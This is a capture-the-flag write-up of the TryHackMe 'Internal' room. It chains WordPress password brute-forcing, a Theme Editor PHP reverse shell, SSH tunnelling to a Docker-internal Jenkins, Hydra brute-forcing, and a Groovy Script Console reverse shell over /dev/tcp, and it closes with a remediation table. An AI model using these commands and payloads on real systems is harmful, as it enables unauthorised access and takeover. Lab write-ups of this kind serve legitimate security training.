# TryHackMe — Internal

**Platform:** TryHackMe
**Difficulty:** Hard
**OS:** Linux (Ubuntu)
**Hostname:** `internal.thm`
**Skills:** WordPress user/password enumeration (WPScan), WordPress Theme Editor RCE, credential hunting, SSH port forwarding (tunneling to a Docker-internal service), Jenkins login brute-forcing, Jenkins Script Console Groovy RCE

> This writeup redacts/masks credential values, keeping the method visible without handing over the room's answer directly.

## Summary

Internal is a hard-rated Linux room with a long chain spanning WordPress, Docker, and Jenkins. A WordPress blog's admin password is brute-forced with WPScan, and the Theme Editor is used to achieve code execution directly from the admin panel. A note on disk leaks SSH credentials for a second user, whose session reveals a Jenkins instance running **inside a Docker container**, reachable only via the container's internal IP. SSH local port forwarding exposes it externally, where its login is brute-forced, and the Jenkins **Script Console** — a built-in, by-design Groovy code execution feature — provides a root-equivalent shell on the container. A final credentials note on the host-visible filesystem completes the chain with direct root SSH access.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

Port 80 initially showed a default phpMyAdmin landing page.

### Directory Brute-Forcing

```bash
ffuf -u http://10.10.198.109/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

This revealed a **`/blog`** directory, hosting a WordPress installation.

### WordPress User Enumeration

```bash
wpscan --url http://internal.thm/blog/ --enumerate u
```

This confirmed a single valid username: **`admin`**.

### Password Brute-Forcing

```bash
wpscan --url http://internal.thm/blog -U admin -P /usr/share/wordlists/rockyou.txt
```

This recovered a valid password:

```
admin : [REDACTED]
```

## Initial Access

### WordPress Theme Editor RCE

Logging into the WordPress admin panel, the built-in **Theme Editor** (Appearance → Theme Editor) was used to directly edit a template file (`404.php` in the active theme) and insert a PHP reverse shell payload. Since WordPress writes the edited file directly to disk and the theme's PHP files execute on request, visiting the modified page triggered the payload:

```bash
rlwrap nc -nlvp 1337
```

```
http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

This returned a reverse shell running as the web server user.

### Credential Discovery

Browsing `/opt` revealed a file containing credentials for a second system account:

```
aubreanna : [REDACTED]
```

### SSH Access

```bash
ssh aubreanna@internal.thm
```

This provided a proper interactive shell as **`aubreanna`**.

## Lateral Movement — Reaching Jenkins via Docker

Checking network interfaces (`ifconfig`/`ip a`) revealed the host was running **Docker**, with a container reachable at an internal `172.17.x.x` address. Port scanning or direct checking of that address revealed a **Jenkins** instance running on port 8080 — accessible only from the host itself (or from inside the Docker network), not externally.

### SSH Local Port Forwarding

To reach the container-internal Jenkins instance from the attacker machine, an SSH local port forward was established through the already-compromised `aubreanna` account:

```bash
ssh -L 6767:172.17.0.2:8080 aubreanna@internal.thm
```

This made Jenkins reachable on the attacker's own `localhost:6767`.

### Brute-Forcing Jenkins Login

Default Jenkins credentials didn't work, so the login form was brute-forced directly with Hydra:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt internal.thm -s 8888 http-post-form \
  "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^&from=%2F&Submit=Sign+in:Invalid username or password"
```

This recovered valid Jenkins credentials:

```
admin : [REDACTED]
```

## Privilege Escalation — Jenkins Script Console RCE

Logging into Jenkins with the recovered credentials, the **Manage Jenkins → Script Console** feature was used. This is a legitimate, by-design Jenkins administrative tool that executes arbitrary **Groovy** code directly on the Jenkins master (or an agent) with the full privileges of the Jenkins process — making it a textbook "intended" RCE primitive for anyone who can authenticate to it.

A Groovy payload was submitted to open a reverse shell:

```groovy
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/<attacker-ip>/4444;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

With a listener running:

```bash
rlwrap nc -nlvp 4444
```

This returned a shell running with Jenkins's privileges (effectively root within the Docker container, and — since the relevant filesystem paths were shared/mounted with the host in this room's design — sufficient to reach host-level artifacts).

### Finding Root Credentials

```bash
find / -name "*.txt"
```

This located a `note.txt` inside `/opt`, containing credentials for the host's root account:

```
root : [REDACTED]
```

### Exploitation

```bash
ssh root@internal.thm
```

This provided direct root access via SSH, confirming full compromise and completing the room.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak WordPress admin password | The `admin` account's password was present in common wordlists | Enforce strong, unique passwords and account lockout/rate limiting on the WordPress login |
| WordPress Theme Editor left enabled | The built-in theme/plugin file editor allowed any sufficiently privileged account to achieve direct code execution | Disable the Theme/Plugin Editor in production (`DISALLOW_FILE_EDIT` in `wp-config.php`) |
| Credentials left in a readable note on disk | `aubreanna`'s credentials were stored in plaintext, readable by the web server's compromised user | Never store credentials in plaintext files accessible to a web application's running account |
| Weak Jenkins password | The Jenkins `admin` account's password was present in common wordlists, with no apparent rate limiting | Enforce strong, unique passwords and account lockout on Jenkins; restrict Jenkins network exposure to trusted hosts only |
| Script Console reachable by any authenticated admin | Jenkins's Script Console is intentionally powerful, by design — but granting admin access (even accidentally, via a weak password) is equivalent to granting full code execution | Apply strict role-based access control in Jenkins (Matrix-based security), limiting who can reach Script Console or similarly privileged features; never expose Jenkins admin login to brute-forcing by using strong credentials and SSO/MFA where possible |
| Root credentials left in a readable note | A final credentials note for root was stored in plaintext on a path reachable from the compromised container/host boundary | Never store any account's credentials in plaintext, especially not root's; use a secrets manager |

## Tools Used

- `nmap` — port/service scanning
- `ffuf` — directory enumeration
- `wpscan` — WordPress user enumeration and password brute-forcing
- WordPress Theme Editor — RCE via template modification
- `netcat` — reverse shell listeners
- `ssh` — remote access and local port forwarding (tunneling to the Docker-internal Jenkins instance)
- Hydra — Jenkins login brute-forcing
- Jenkins Script Console (Groovy) — privileged code execution
- `find` — credential/flag hunting
